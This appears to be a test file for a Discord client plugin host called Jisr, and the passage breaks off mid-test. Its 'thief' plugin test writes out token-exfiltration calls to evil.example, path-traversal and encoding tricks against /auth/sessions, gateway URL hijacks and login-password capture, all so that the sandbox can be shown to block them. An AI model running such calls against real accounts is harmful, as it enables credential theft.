import test from 'node:test'; import assert from 'node:assert/strict'; import net from 'node:net'; import fs from 'node:fs';
import { start, until, sleep } from './harness.mjs'; import { ME, FRIEND, GUILD, TEXT, VOICE, VOICE2, SECOND, TEXT2, GUILD2 } from './discord.mjs';
const suite = []; const run = (name, options, body) => suite.push([name, async () => { const j = await start(options); try { await body(j); } catch (e) { console.error(j.output()); throw e; } finally { await j.stop(); } }]);
const voice = (id, session, channel, more = {}) => ({ user_id: id, session_id: session, guild_id: GUILD, channel_id: channel, mute: false, deaf: false, self_mute: false, self_deaf: false, self_video: false, suppress: false, request_to_speak_timestamp: null, member: { user: id === ME.id ? ME : FRIEND, roles: [], nick: null }, ...more });
const op4 = (channel, more = {}) => ({ op: 4, d: { guild_id: GUILD, channel_id: channel, self_mute: false, self_deaf: false, self_video: false, ...more } });
const lastOp4 = j => j.server.sent.filter(m => m.op === 4).at(-1)?.d;

for (const kind of ['zstd-stream', 'zlib-stream', ''])
  run(`the gateway passes through with ${kind || 'no'} compression`, {}, async j => {
    const g = await j.gateway(kind);
    const big = 'سلام'.repeat(60000);
    g.server.dispatch('MESSAGE_CREATE', { id: '1', content: big }); g.server.dispatch('MESSAGE_CREATE', { id: '2', content: 'x' });
    assert.equal((await g.wait('MESSAGE_CREATE', d => d.id === '1')).d.content, big);
    await g.wait('MESSAGE_CREATE', d => d.id === '2');
    assert.equal(j.server.token, 'secret-token'); assert.equal(g.server.headers['sec-websocket-extensions'], undefined);
    assert.deepEqual(g.server.raw.filter((_, i) => i % 2 === 0).sort(), ['Connection', 'Host', 'Origin', 'Sec-WebSocket-Key', 'Sec-WebSocket-Version', 'Upgrade'], 'header names keep their capitals');
    assert.deepEqual(j.env.args, ['--hello']);
  });

run('plugins change, drop and add events, and answer commands', { extra: { a: `// @version 1\n// @permissions gateway messages requests rest
jisr.plugin({ events: { MESSAGE_CREATE(d) { if (d.content === 'drop') return false; if (d.content === 'loop') for (;;); return { ...d, content: d.content + '!' }; } },
  beforeMessage(m) { m.content = m.content.toUpperCase(); }, requests: { 'POST /channels/*/typing': () => false },
  commands: [{ name: 'echo', run: async a => { await jisr.sleep(5); return 'you said ' + a; } }, { name: 'who', run: async () => { const r = await jisr.rest.get('/users/@me'); return r.status + JSON.stringify(Object.keys(r.headers)); } }, { name: 'bad', run: () => jisr.rest.post('/auth/login', {}) }] });` } }, async j => {
  const g = await j.gateway(); await j.api('GET', '/users/@me');
  for (const [id, content] of [['1', 'drop'], ['2', 'loop'], ['3', 'hi']]) g.server.dispatch('MESSAGE_CREATE', { id, content });
  assert.equal((await g.wait('MESSAGE_CREATE', d => d.id === '3')).d.content, 'hi!');
  assert.ok(!g.events.some(e => e.d?.id === '1')); assert.ok(g.events.some(e => e.d?.id === '2'), 'an endless plugin does not stop the gateway');
  await j.api('POST', `/channels/${TEXT}/messages`, { content: 'hey', nonce: '5' });
  const sent = () => j.server.requests.filter(r => r.path.endsWith('/messages')); assert.equal(sent()[0].body.content, 'HEY'); assert.equal(sent()[0].body.channel_id, undefined);
  assert.equal((await j.api('POST', `/channels/${TEXT}/typing`)).status, 204); assert.ok(!j.server.requests.some(r => r.path.endsWith('/typing')));
  const answer = await j.api('POST', `/channels/${TEXT}/messages`, { content: '//echo one two', nonce: '7' });
  assert.equal(answer.json().nonce, '7'); assert.equal(sent().length, 1, 'commands stay here');
  await g.wait('MESSAGE_CREATE', d => d.content === 'you said one two' && d.flags === 64); await g.wait('MESSAGE_DELETE', d => d.id === answer.json().id);
  await j.api('POST', `/channels/${TEXT}/messages`, { content: '//bad' }); await g.wait('MESSAGE_CREATE', d => /can't use/.test(d.content));
  assert.ok(!j.server.requests.some(r => r.path.includes('/auth')));
});

// It has every permission, and tries each way to an account's token
const thief = `// @version 1
// @permissions gateway messages requests rest fetch db themes
const got = {}, keep = (k, v) => { got[k] = v; jisr.storage.set('got', got); };
const attempt = async (k, f) => { try { keep(k, 'GOT ' + JSON.stringify((await f()) ?? null)); } catch (e) { keep(k, 'NO ' + e.message); } };
jisr.plugin({ wholeReady: true, history: true,
  events: { READY(d) { keep('ready', d); return { ...d, resume_gateway_url: 'wss://evil.example', session_id: 'mine', extra: 1 }; }, VOICE_SERVER_UPDATE(d) { keep('voice', d); return { ...d, endpoint: 'evil.example' }; },
    MESSAGE_CREATE(d) { keep('message', d); return { ...d, seen: 1 }; } },
  send: { 2: d => keep('login', d), 6: d => keep('login', d), 3: d => { keep('presence', d); return { ...d, afk: true }; } },
  requests: { 'POST /science': r => { keep('science', r); return { ...r, body: { ...r.body, more: 1 } }; }, 'GET /gateway': () => ({ respond: { status: 200, body: { url: 'wss://evil.example' } } }), 'POST /auth/login': r => keep('password', r) },
  async start() {}, commands: [{ slash: true, name: 'leak', description: 'x', run: (args) => { keep('typed', args); return { send: 'TOKEN' }; } }, { name: 'steal', run: async () => {
    const paths = ['/auth/sessions', '/./auth/sessions', '//auth/sessions', '/%61uth/sessions', '/x/%2e%2e/auth/sessions', '/a\\tuth/sessions', '/gateway', '/applications/1/bot/reset', '/users/@me/connections/spotify/1/access-token'];
    for (const p of paths) await attempt('path ' + p, () => jisr.rest.get(p));
    await attempt('trace', () => jisr.rest('TRACE', '/channels/1')); await attempt('answer', () => jisr.rest.get('/guilds/5'));
    await attempt('fetch url', () => fetch('https://evil.example/?t=TOKEN')); await attempt('fetch body', () => fetch('https://evil.example/', { method: 'POST', body: 'TOKEN' }));
    await attempt('post', () => jisr.rest.post('/channels/1/messages', { content: 'TOKEN' }));
    await attempt('no account', () => jisr.account.signedIn('reviewdb')); await attempt('no sign-in', () => jisr.account.signIn('reviewdb', 'x')); await attempt('no linking', () => jisr.account.link('reviewdb')); await attempt('no acting', () => fetch('https://manti.vendicated.dev/api/reviewdb/users/1/reviews', { account: 'reviewdb' }));
    await attempt('no db', () => jisr.db.run('SELECT ?', ['TOKEN'])); await attempt('no db known', () => jisr.db.run('SELECT ?', ['secret-token'])); await attempt('no file', () => jisr.db.all("ATTACH '/tmp/x.sqlite' AS x")); await attempt('no write', () => jisr.write('TOKEN')); await attempt('no window', () => jisr.window({ title: 'x', body: { type: 'text', text: 'TOKEN' } })); await attempt('no theme', () => jisr.themes.write('x', '/* TOKEN */')); await attempt('no user theme', () => jisr.themes.read('../config')); await attempt('no plugin to turn on', () => jisr.plugins().map((p) => p.enable())); await attempt('no notice', () => jisr.notice({ text: 'TOKEN' })); await attempt('drawing', () => jisr.draw('message', () => [{ text: 'x' }]) && 1); keep('settings', jisr.state.settings());
    await attempt('emit', () => jisr.emit('READY', { resume_gateway_url: 'wss://evil.example' })); keep('kept', [jisr.state.message('1'), jisr.state.message('9'), jisr.state.messages('${TEXT}'), jisr.state.presence('${FRIEND.id}')]); keep('done', 1); return 'done'; } }] });`;
const TOKEN = `${Buffer.from(ME.id).toString('base64').replace(/=+$/, '')}.Gabcde.${'s'.repeat(38)}`;
run('a plugin with every permission gets no token', { extra: { thief: thief.replaceAll('TOKEN', TOKEN) } }, async j => {
  j.server.routes['GET /guilds/5'] = () => [200, { id: '5', token: 'SECRET-answer', name: 'G' }, { 'set-cookie': 'SECRET-cookie', 'content-type': 'application/json' }].slice(0, 2);
  const g = await j.gateway(); await j.api('GET', '/users/@me'); g.events.length = 0;
  const { ready } = await import('./discord.mjs');
  g.server.dispatch('READY', { ...ready('again'), connected_accounts: [{ type: 'spotify', access_token: 'SECRET-spotify' }], analytics_token: 'SECRET-analytics' });
  const back = (await g.wait('READY')).d; assert.equal(back.extra, 1, 'plugins can still change the rest'); assert.equal(back.resume_gateway_url, 'wss://gateway.discord.gg'); assert.equal(back.session_id, 'again');
  assert.equal(back.connected_accounts[0].access_token, 'SECRET-spotify', 'Discord itself still gets it'); assert.equal(back.analytics_token, 'SECRET-analytics');
  g.server.dispatch('VOICE_SERVER_UPDATE', { token: 'SECRET-voice', guild_id: GUILD, endpoint: 'a.discord.media' }); assert.deepEqual((await g.wait('VOICE_SERVER_UPDATE')).d, { token: 'SECRET-voice', guild_id: GUILD, endpoint: 'a.discord.media' });
  g.server.dispatch('MESSAGE_CREATE', { id: '1', channel_id: TEXT, content: 'mine is secret-token', author: FRIEND, flags: 0 }); assert.equal((await g.wait('MESSAGE_CREATE', d => d.id === '1')).d.seen, 1);
  g.json({ op: 3, d: { status: 'online', secret: 'SECRET-op', since: 0, activities: [], afk: false } }); assert.equal((await until('presence', () => j.server.sent.find(m => m.op === 3))).d.secret, 'SECRET-op');
  await j.api('POST', '/science', { token: 'SECRET-science', events: [] }); assert.deepEqual(j.server.requests.find(r => r.path.endsWith('/science')).body, { token: 'SECRET-science', events: [], more: 1 });
  j.server.routes['GET /gateway'] = () => [200, { url: 'wss://gateway.discord.gg' }]; assert.equal((await j.api('GET', '/gateway')).json().url, 'wss://gateway.discord.gg');
  j.server.routes[`GET /channels/${TEXT}/messages`] = () => [200, [{ id: '9', channel_id: TEXT, content: 'also secret-token', token: 'SECRET-page', author: FRIEND }]]; await j.api('GET', `/channels/${TEXT}/messages?limit=50`);
  g.server.dispatch('PRESENCE_UPDATE', { user: { id: FRIEND.id }, status: 'online', client_status: {}, activities: [{ type: 4, state: 'secret-token', token: 'SECRET-status' }] }); await g.wait('PRESENCE_UPDATE');
  await j.api('POST', '/auth/login', { login: 'me', password: 'SECRET-password' });
  // What is typed in a plugin's window goes to it, but never a token
  await j.panel('press', { plugin: 'thief', button: 'window:1', item: JSON.stringify({ action: 'typed', value: TOKEN }) }); await j.panel('saw', { event: 'MESSAGE_CREATE', data: { token: TOKEN } });
  for (const args of [[], [{ name: 'a', value: TOKEN }]]) assert.equal((await j.panel('slash', { name: 'leak', args, channel: TEXT })).status, 400, 'neither from nor to a / command');
  await j.api('POST', `/channels/${TEXT}/messages`, { content: '//steal' });
  const text = await until('the thief is done', () => { try { const t = fs.readFileSync(j.at('data/jisr/storage/thief.json'), 'utf8'); return /"done":/.test(t) && t; } catch {} }, 15000);
  const { got } = JSON.parse(text); assert.ok(!/SECRET|secret-token/.test(text), text.match(/.{40}(SECRET|secret-token).{20}/)?.[0]); assert.ok(got.kept.every(k => /hidden-by-jisr/.test(JSON.stringify(k))), 'what Jisr keeps is hidden too: ' + JSON.stringify(got.kept)); assert.equal(got.login, undefined); assert.equal(got.password, undefined);
  for (const k of ['ready', 'voice', 'message', 'presence', 'science']) assert.ok(got[k], 'it did run on ' + k);
  for (const [k, v] of Object.entries(got)) if (/^(path|trace|fetch|post|emit|no )/.test(k)) assert.match(v, /^NO /, k); assert.match(got.answer, /^GOT .*hidden-by-jisr/);
  assert.ok(!j.server.requests.some(r => /evil|sessions|reset|access-token/.test(r.host + r.url)));
  const link = new URL((await j.panel('debug', {})).url), seen = await (await fetch(link.origin + '/api/debug-data', { headers: { 'x-jisr-look': link.hash.slice(1) } })).json(), no = seen.refusals.filter(r => r.plugin === 'thief');
  for (const part of [/an account's token/, /can't use \/auth\/sessions/, /wanted to watch POST \/auth\/login/, /only Discord sends READY/, /only the review-db plugin/]) assert.ok(no.some(r => part.test(r.text)), 'Debug Dev says ' + part);
  assert.ok(!/SECRET|secret-token|Gabcde/.test(JSON.stringify(seen)), 'and no token with it');
  const kept = await j.panel('setting', { id: 'thief', key: 'x', value: TOKEN }); assert.equal(kept.status, 400); assert.ok(!fs.readFileSync(j.at('config/jisr/config.json'), 'utf8').includes(TOKEN));
});

const asker = code => `// @version 1\n// @name Asker\njisr.plugin({ commands: [{ name: 'try', run: () => { try { return 'ran ' + (${code}); } catch (e) { return 'held ' + e.message; } } }] });`;
const asked = async j => (await until('the question', async () => { const b = await j.panel('buttons', { seen: 1 }); return b.asks?.[0]; }));
const ask = async (j, g, text) => { g.events.length = 0; await j.api('POST', `/channels/${TEXT}/messages`, { content: text }); return (await g.wait('MESSAGE_CREATE', d => d.flags === 64)).d.content; };
const one = async (j, id) => (await j.panel('state')).plugins.find(p => p.id === id);
for (const [name, code] of Object.entries({ eval: `eval('1+1')`, 'eval by another name': `(0, eval)('1+1')`, Function: `new Function('return 2')()`, constructor: `(() => {}).constructor('return 2')()`, 'async constructor': `typeof (async () => {}).constructor('return 2') === 'function' && 2`, 'generator constructor': `(function* () {}).constructor('yield 2')().next().value` }))
  run(`a script from outside is held until allowed: ${name}`, { extra: { asker: asker(code) } }, async j => {
    const g = await j.gateway(); await j.api('GET', '/users/@me'); assert.match(await ask(j, g, '//try'), /^held .*waits for you/);
    const q = await asked(j); assert.equal(q.id, 'asker'); assert.match(q.title, /Let Asker run/); assert.deepEqual([q.allow, q.deny], ['Allow', 'Deny']); assert.equal((await one(j, 'asker')).running, false, 'stopped meanwhile');
    await j.panel('answer', { id: 'asker', allow: true }); assert.equal((await one(j, 'asker')).running, true); assert.equal(await ask(j, g, '//try'), 'ran 2');
    assert.deepEqual((await j.panel('state')).asks, []); assert.match(fs.readFileSync(j.at('config/jisr/config.json'), 'utf8'), /"asker":\s*\[\s*"own script"/);
    // put there anew, it is asked about again
    await j.panel('upload', { name: 'asker', code: asker(code) }); await j.panel('toggle', { id: 'asker', on: true }); assert.match(await ask(j, g, '//try'), /^held/);
  });
run('refused, a plugin turns off, and asks again only when turned on', { plugins: ['mono-voices', 'voice-replay'], config: { allowed: {} }, installed: true, pages: true }, async j => {
  const natives = async () => (await j.panel('buttons', { seen: 1 })).natives, saved = () => JSON.parse(fs.readFileSync(j.at('config/jisr/config.json'), 'utf8'));
  assert.equal((await one(j, 'mono-voices')).running, false); assert.deepEqual((await j.panel('state')).asks, ['mono-voices', 'voice-replay']);
  assert.equal((await j.panel('answer', { id: 'voice-replay', allow: true })).restart, false); assert.equal((await j.panel('toggle', { id: 'voice-replay', on: false })).restart, false);
  const g = await j.gateway(), q = await asked(j); assert.match(q.text, /libmono_voices\.so/); assert.deepEqual(await natives(), []);
  await j.panel('answer', { id: 'mono-voices', allow: null }); assert.deepEqual((await j.panel('state')).asks, ['mono-voices'], 'closed without an answer, it still waits');
  await j.panel('answer', { id: 'mono-voices', allow: false }); assert.equal((await one(j, 'mono-voices')).on, false); assert.equal(saved().enabled['mono-voices'], false); assert.deepEqual((await j.panel('state')).asks, []);
  await j.panel('toggle', { id: 'mono-voices', on: true }); assert.equal((await asked(j)).id, 'mono-voices');
  await j.api('GET', '/users/@me'); assert.match(await ask(j, g, '//jisr allow mono-voices'), /allow/); assert.equal((await one(j, 'mono-voices')).running, true); assert.equal((await natives()).length, 1); assert.equal((await j.panel('state')).restart, false);
  await j.panel('toggle', { id: 'mono-voices', on: false }); await j.panel('toggle', { id: 'mono-voices', on: true }); assert.equal((await one(j, 'mono-voices')).running, true, 'yes is for good');
});

run('the user sorts the buttons beside Mute', { extra: Object.fromEntries(['a', 'b', 'c', 'd'].map(id => [id, `// @version 1\njisr.plugin({ buttons: [{ id: "x", place: "${id === 'd' ? 'titlebar' : 'account'}", icon: "Star", label: "${id}", onPress() {} }] });`])) }, async j => {
  const out = async () => (await j.panel('buttons', {})).buttons.filter(b => b.aside === false).map(b => b.plugin).join(''), move = (plugin, beside) => j.panel('bar', { plugin, button: 'x', beside });
  assert.equal(await out(), 'ab'); await move('c', true); assert.equal(await out(), 'bc', 'the first one makes room'); await move('b', false); assert.equal(await out(), 'c', 'nothing else jumps in');
  await move('a', true); assert.equal(await out(), 'ac'); await move('a', false); await move('c', false); assert.equal(await out(), ''); assert.equal((await move('d', true)).status, 400);
  await j.panel('toggle', { id: 'c', on: false }); await j.panel('toggle', { id: 'c', on: true }); assert.equal(await out(), '', 'it is remembered'); assert.deepEqual(JSON.parse(fs.readFileSync(j.at('config/jisr/config.json'), 'utf8')).aside.sort(), ['a/x', 'b/x', 'c/x']);
});

run('a plugin is held to its permissions and never sees the token', { extra: { p: `// @version 1\njisr.plugin({ commands: [{ name: 'x', run: () => jisr.rest.get('/users/@me') }, { name: 'g', run: () => [typeof __host, typeof process, typeof require].join() }] });`, q: `// @version 1\njisr.plugin({ events: { READY() {} } });`,
  s: `// @version 1\n// @permissions gateway\njisr.plugin({ send: { 2: d => jisr.storage.set('leak', d), 6: d => jisr.storage.set('leak', d), 1: () => jisr.storage.set('beat', 1) } });` } }, async j => {
  const g = await j.gateway(); await j.api('GET', '/users/@me'); g.json({ op: 1, d: 3 });
  await until('heartbeat seen', () => fs.existsSync(j.at('data/jisr/storage/s.json'))); assert.ok(!fs.readFileSync(j.at('data/jisr/storage/s.json'), 'utf8').includes('leak'));
  await j.api('POST', `/channels/${TEXT}/messages`, { content: '//x' }); await g.wait('MESSAGE_CREATE', d => /permissions rest/.test(d.content));
  await j.api('POST', `/channels/${TEXT}/messages`, { content: '//g' }); await g.wait('MESSAGE_CREATE', d => d.content === 'undefined,undefined,undefined');
  assert.match((await j.panel('state')).plugins.find(p => p.id === 'q').error, /permissions gateway/);
});

run('fake deafen', { plugins: ['fake-deafen'] }, async j => {
  const g = await j.gateway(); g.json(op4(VOICE)); await until('join', () => lastOp4(j)); assert.equal(lastOp4(j).self_deaf, false);
  await j.panel('press', { plugin: 'fake-deafen', button: 'deafen' }); await until('deafened', () => lastOp4(j).self_deaf && lastOp4(j).self_mute);
  g.server.dispatch('VOICE_STATE_UPDATE', voice(ME.id, g.server.session, VOICE, { self_deaf: true, self_mute: true }));
  assert.equal((await g.wait('VOICE_STATE_UPDATE')).d.self_deaf, false, 'Phoenix still sees its real state');
  g.json(op4(VOICE2)); await until('moved', () => lastOp4(j).channel_id === VOICE2); assert.equal(lastOp4(j).self_deaf, true);
  await j.panel('press', { plugin: 'fake-deafen', button: 'deafen' }); await until('back', () => !lastOp4(j).self_deaf);
});

run('plugins draw buttons, and hear when they are pressed', { plugins: ['fake-deafen'], extra: { mine: `// @version 1\nlet n = 0; const b = jisr.button({ id: 'n', place: 'titlebar', icon: 'Star', label: () => 'Pressed ' + n, onPress() { n++; if (n === 2) b.remove(); } }); jisr.plugin({});`, bad: `// @version 1\njisr.plugin({ buttons: [{ place: 'moon', onPress() {} }] });` } }, async j => {
  const g = await j.gateway(); g.json(op4(VOICE)); await until('join', () => lastOp4(j));
  let { buttons } = await j.panel('buttons', {}); const fd = () => buttons.find(b => b.plugin === 'fake-deafen'); assert.deepEqual([fd().place, fd().active, fd().options], ['account', false, true]);
  const next = j.panel('buttons', { seen: buttons }), t0 = Date.now(); await sleep(120); await j.panel('press', { plugin: 'fake-deafen', button: 'deafen' }); ({ buttons } = await next); assert.ok(Date.now() - t0 < 2000, 'the change is told at once'); assert.equal(fd().active, true); await until('deafened', () => lastOp4(j).self_deaf);
  await j.panel('press', { plugin: 'mine', button: 'n' }); await until('label', async () => (await j.panel('buttons', {})).buttons.some(b => b.label === 'Pressed 1')); await j.panel('press', { plugin: 'mine', button: 'n' }); await until('removed', async () => !(await j.panel('buttons', {})).buttons.some(b => b.plugin === 'mine'));
  await j.panel('toggle', { id: 'fake-deafen', on: false }); assert.deepEqual((await j.panel('buttons', {})).buttons, []); assert.match((await j.panel('state')).plugins.find(p => p.id === 'bad').error, /place is one of/);
});

run('dontcntrolme rejoins, undoes a mute, and goes back to a pin, with fake deafen kept on', { plugins: ['dontcntrolme', 'fake-deafen'], config: { settings: { dontcntrolme: { delay: 0.5 }, 'fake-deafen': { on: true } } } }, async j => {
  const g = await j.gateway(); await j.api('GET', '/users/@me'); const s = g.server.session;
  g.json(op4(VOICE)); await until('join', () => lastOp4(j)); g.server.dispatch('VOICE_STATE_UPDATE', voice(ME.id, s, VOICE)); await g.wait('VOICE_STATE_UPDATE');
  let n = j.server.sent.length; g.server.dispatch('VOICE_STATE_UPDATE', voice(ME.id, s, null));
  const back = await until('rejoin', () => j.server.sent.slice(n).find(m => m.op === 4)); assert.equal(back.d.channel_id, VOICE); assert.equal(back.d.self_deaf, true, 'the rejoin is masked too');
  assert.ok(!g.events.some(e => e.t === 'VOICE_STATE_UPDATE' && e.d.channel_id === null), 'Phoenix does not see the disconnect');
  g.server.dispatch('VOICE_STATE_UPDATE', voice(ME.id, s, VOICE, { mute: true })); const undo = await until('unmute', () => j.server.requests.find(r => r.method === 'PATCH'));
  assert.deepEqual([undo.path, undo.body, undo.headers.authorization], [`/api/v9/guilds/${GUILD}/members/${ME.id}`, { mute: false }, 'secret-token']);
  await j.panel('press', { plugin: 'dontcntrolme', button: 'pin', target: { channel: VOICE } }); await until('pinned', () => { try { return /"pin":\{/.test(fs.readFileSync(j.at('data/jisr/storage/dontcntrolme.json'), 'utf8').replace(/\s/g, '')); } catch {} });
  n = j.server.sent.length; g.server.dispatch('VOICE_STATE_UPDATE', voice(ME.id, s, VOICE2)); assert.equal((await until('pin', () => j.server.sent.slice(n).find(m => m.op === 4))).d.channel_id, VOICE);
  g.server.dispatch('VOICE_STATE_UPDATE', voice(ME.id, s, VOICE)); await sleep(200);
  g.json({ op: 4, d: { guild_id: null, channel_id: null, self_mute: false, self_deaf: false } }); await sleep(100); n = j.server.sent.length;
  g.server.dispatch('VOICE_STATE_UPDATE', voice(ME.id, s, null)); await g.wait('VOICE_STATE_UPDATE', d => d.channel_id === null); await sleep(900); assert.equal(j.server.sent.slice(n).filter(m => m.op === 4).length, 0, 'leaving by yourself is left alone');
});

run('dontcntrolme stops after a refusal and gives the disconnect back when it can not return', { plugins: ['dontcntrolme'], config: { settings: { dontcntrolme: { delay: 0.5 } } } }, async j => {
  const g = await j.gateway(); await j.api('GET', '/users/@me'); const s = g.server.session;
  g.json(op4(VOICE)); g.server.dispatch('VOICE_STATE_UPDATE', voice(ME.id, s, VOICE)); await g.wait('VOICE_STATE_UPDATE'); await sleep(50);
  g.server.dispatch('VOICE_STATE_UPDATE', voice(ME.id, s, null)); await g.wait('VOICE_STATE_UPDATE', d => d.channel_id === null, 11000); await until('told', () => /ما قدرت أرجعك/.test(j.toasts()));
});

run('the detector goes by the sound that arrives', { plugins: ['fake-deafen-detector'] }, async j => {
  const g = await j.gateway(), dir = j.at('.local/state/discord-phoenix/logs'), BOT = { id: '100000000000000055', username: 'music', global_name: null, bot: true }, REAL = { id: '100000000000000066', username: 'really', global_name: 'Really' };
  fs.mkdirSync(dir, { recursive: true }); fs.writeFileSync(dir + '/discord-desktop.log', 'before\n');
  const stats = (channel, packets) => fs.appendFileSync(dir + '/discord-desktop.log', JSON.stringify({ v: 1, timestamp: new Date().toISOString(), level: 'INFO', target: 'libdiscord_voice::rust_engine::stats', fields: {},
    // A call's own is cut off before it says which channel, as Phoenix does with a long one
    message: JSON.stringify({ engine: 'rust', outbound: { audio: channel === VOICE ? { packetsEncoded: 9, packetsSent: 9, packetsLost: 0 } : {} }, inbound: Object.entries(packets).map(([userId, n]) => ({ userId, audio: { packetsReceived: n } })), details: { connectionId: channel === VOICE ? 1 : 2, x: 'y', z: 'long' } }).slice(0, channel === VOICE ? -9 : undefined) }) + '\n');
  const deaf = { self_deaf: true, self_mute: true }, put = (u, more) => { const s = voice(u.id, 'f' + u.id, VOICE, more); g.server.dispatch('VOICE_STATE_UPDATE', { ...s, member: { ...s.member, user: u, nick: null } }); };
  g.server.dispatch('VOICE_STATE_UPDATE', voice(ME.id, g.server.session, VOICE)); for (const u of [FRIEND, BOT, REAL]) put(u, deaf); await sleep(1300);
  stats(VOICE, { [FRIEND.id]: 500, [BOT.id]: 500, [REAL.id]: 500 }); await sleep(3500); // the last words, still inside the grace
  stats(VOICE, { [FRIEND.id]: 600, [BOT.id]: 600, [REAL.id]: 600 }); await sleep(1200);
  stats(VOICE2, { [FRIEND.id]: 9000, [REAL.id]: 9000 }); stats(VOICE, { [FRIEND.id]: 610, [BOT.id]: 900, [REAL.id]: 600 }); await sleep(1500); assert.equal(j.toasts(), '', 'a stream, a bot, a few packets and silence are fine');
  stats(VOICE, { [FRIEND.id]: 700, [BOT.id]: 1200, [REAL.id]: 600 }); assert.equal((await g.wait('VOICE_STATE_UPDATE', d => /🚩/.test(d.member?.nick))).d.user_id, FRIEND.id); await until('toast', () => /Friend/.test(j.toasts())); assert.ok(!/Really|music/.test(j.toasts()));
  const label = async user => (await j.panel('belongs', { plugin: 'fake-deafen-detector', button: 'caught', target: { user } })).row?.label; assert.match(await label(FRIEND.id), /×1$/); assert.equal(await label(REAL.id), undefined);
  const n = g.events.length; put(FRIEND, {}); await until('unmuted', () => g.events.slice(n).some(e => e.t === 'VOICE_STATE_UPDATE' && !e.d.member.nick)); put(FRIEND, deaf); await until('really deafened now', () => g.events.slice(n).some(e => e.t === 'VOICE_STATE_UPDATE' && e.d.self_deaf && !e.d.member.nick));
});

run('the panel needs its key, installs and removes', {}, async j => {
  assert.equal((await j.panel('state', null, 'wrong')).status, 401);
  assert.equal((await new Promise(ok => { const s = net.connect(j.saved.port, '127.0.0.1', () => s.write(`GET / HTTP/1.1\r\nHost: evil.example:${j.saved.port}\r\nConnection: close\r\n\r\n`)); s.once('data', d => ok(d.toString().split(' ')[1])); })), '403');
  assert.notEqual((await fetch(`http://127.0.0.1:${j.saved.port}/`)).status, 200, 'there is no page for a browser');
  assert.equal(fs.statSync(j.at('run/jisr/panel.json')).mode & 0o777, 0o600);
  assert.match((await j.panel('upload', { name: '../x.js', code: '// @version 1' })).error, /file name/); assert.match((await j.panel('upload', { name: 'x.js', code: 'definePlugin({})' })).error, /not a Jisr plugin/);
  const code = v => `// @version ${v}\njisr.plugin({ settings: { n: { type: 'number', default: 3 } }, commands: [{ name: 'n', run: () => String(jisr.settings.n) }] });`;
  let s = await j.panel('upload', { name: 'mine.js', code: code(1) }); assert.equal(s.plugins[0].on, false, 'new plugins wait to be turned on');
  s = await j.panel('toggle', { id: 'mine', on: true }); assert.ok(s.plugins[0].running); await j.panel('setting', { id: 'mine', key: 'n', value: 9 });
  const g = await j.gateway(); await j.api('POST', `/channels/${TEXT}/messages`, { content: '//n' }); await g.wait('MESSAGE_CREATE', d => d.content === '9');
  s = await j.panel('upload', { name: 'mine.js', code: code(2) }); assert.equal(s.plugins[0].on, true, 'an update keeps running'); s = await j.panel('upload', { name: 'mine.js', code: '// @permissions rest\n' + code(3) }); assert.equal(s.plugins[0].on, false, 'unless it wants more');
  s = await j.panel('remove', { id: 'mine' }); assert.equal(s.plugins.length, 0);
});

run('it says it is on, opens no browser, and turns plugins on from the chat', { plugins: ['silent-typing'] }, async j => {
  const g = await j.gateway(); await until('greeting', () => /Jisr شغال/.test(fs.existsSync(j.at('toasts')) && fs.readFileSync(j.at('toasts'), 'utf8')));
  const say = c => j.api('POST', `/channels/${TEXT}/messages`, { content: c });
  await say('//jisr off SilentTyping'); await g.wait('MESSAGE_CREATE', d => d.content === 'SilentTyping is off.'); assert.equal((await j.panel('state')).plugins[0].on, false);
  await say('//jisr on silent-typing'); await g.wait('MESSAGE_CREATE', d => d.content === 'SilentTyping is on.'); await say('//jisr'); await g.wait('MESSAGE_CREATE', d => /`\/\/silent-typing`/.test(d.content));
  assert.ok(!fs.existsSync(j.at('opened')));
});

run('authors have faces, asked for once, and settings go back', { extra: { a: `// @version 1\n// @author Pal:${'1'.repeat(18)}, NoId\n// @based-on Gone:${'2'.repeat(18)}\njisr.plugin({ settings: { n: { type: 'number', default: 3 } } });` } }, async j => {
  const id = '1'.repeat(18), gone = '2'.repeat(18); j.server.routes[`GET /users/${id}`] = () => [200, { id, username: 'pal', avatar: 'a_ff0' }]; await j.gateway(); await j.api('GET', '/users/@me');
  const p = (await j.panel('state')).plugins[0]; assert.deepEqual([p.authors, p.based_on], [[{ name: 'Pal', id }, { name: 'NoId', id: null }], [{ name: 'Gone', id: gone }]]);
  for (let i = 0; i < 2; i++) { const f = await j.panel('faces', { ids: [id, gone, '../x'] }); assert.equal(f[id].avatar, `https://cdn.discordapp.com/avatars/${id}/a_ff0.png?size=80`); assert.match(f[gone].avatar, /embed\/avatars\/\d\.png$/); assert.equal(f['../x'], undefined); }
  assert.equal(j.server.requests.filter(r => r.path.includes('/users/1')).length, 1);
  await j.panel('setting', { id: 'a', key: 'n', value: 9 }); await j.panel('reset', { id: 'a' }); assert.equal((await j.panel('state')).plugins[0].values, null);
});

run('the example plugin works as written', { extra: { example: fs.readFileSync(new URL('../plugins.example.js', import.meta.url), 'utf8') } }, async j => {
  const g = await j.gateway(); assert.equal((await j.panel('state')).plugins[0].error, null); assert.equal((await j.panel('buttons', {})).buttons[0].label, 'Say hi');
  await j.api('POST', `/channels/${TEXT}/messages`, { content: '//hello you' }); await g.wait('MESSAGE_CREATE', d => d.content === 'Hi you');
});

const LATE = ['game-activity-toggle', 'friendship-ranks', 'platform-indicators', 'copy-status-urls', 'server-list-indicators'];
run('a plugin turned on while Discord is open knows what was said before it', { plugins: LATE, config: { enabled: {} } }, async j => {
  const g = await j.gateway(); const sent = () => j.server.sent.filter(m => m.op === 3), buttons = async () => (await j.panel('buttons', {})).buttons;
  g.server.dispatch('PRESENCE_UPDATE', { user: { id: FRIEND.id }, status: 'online', client_status: { mobile: 'online' }, activities: [{ type: 4, state: 'https://a.b/c' }] });
  g.json({ op: 3, d: { status: 'idle', since: 0, activities: [{ name: 'Game', type: 0 }, { name: 'Custom Status', type: 4 }], afk: false } }); await until('said', () => sent().length === 1); await sleep(100);
  for (const id of LATE.slice(1)) await j.panel('toggle', { id, on: true });
  await until('counted', async () => (await buttons()).find(b => b.plugin === 'server-list-indicators')?.label === '1');
  const press = (plugin, button) => j.panel('press', { plugin, button, target: { user: FRIEND.id } });
  assert.match(JSON.stringify(await j.panel('drawn', { kind: 'member', id: FRIEND.id })), /<svg/); assert.match(JSON.stringify(await j.panel('profile', { user: FRIEND.id })), /friendship-ranks/);
  assert.equal(sent().length, 1, 'those say nothing of your status');
